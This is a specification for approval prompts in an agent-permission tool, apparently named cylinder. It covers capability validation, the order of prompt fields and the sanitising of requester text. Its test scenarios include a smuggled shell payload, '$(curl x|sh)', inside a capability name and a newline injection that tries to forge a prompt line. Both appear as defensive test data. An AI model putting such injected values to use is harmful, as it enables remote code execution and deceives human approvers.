# approval-prompts Specification

## Purpose
Keeps approval decisions about what is actually requested: the owner sees the canonical capabilities and cylinder's own risk summary before any text an agent supplied.

## Requirements

### Requirement: Capabilities are validated before anything sees them
Every command that takes a capability SHALL parse it with the kernel grammar before policy, prompts or plugins see it; an invalid capability SHALL be denied with the parse error.

#### Scenario: Hostile resource in a check
- **WHEN** `cy policy check 'deploy-box:$(curl x|sh)#run'` runs
- **THEN** the result is `deny` with an invalid-capability reason and no plugin is asked about it

### Requirement: Prompt order
An approval prompt SHALL show, in this order: the verdict needed; the canonical capability set (deduplicated, sorted, each with its verdict and labels); a risk summary computed by cylinder (labels such as `env=prod`, write or admin access, and whether the project's policy is awaiting acceptance); and last, only when the requester supplied a reason, one line starting with `requester says:`.

#### Scenario: Reason comes last
- **WHEN** a prompt is rendered for two capabilities with the reason `routine log rotation`
- **THEN** the capability lines and the risk lines come before the final line `requester says: "routine log rotation"`

### Requirement: Requester text cannot forge prompt structure
The requester's reason SHALL be rendered on a single line: control characters, including newlines, SHALL be replaced, it SHALL be quoted and truncated to 200 characters. In JSON form it SHALL be the field `requester_says`, after the capability and risk fields.

#### Scenario: Newline in the reason
- **WHEN** the reason is `ok\nCapabilities: none`
- **THEN** the prompt has no line starting with `Capabilities: none` and the last line starts with `requester says:`
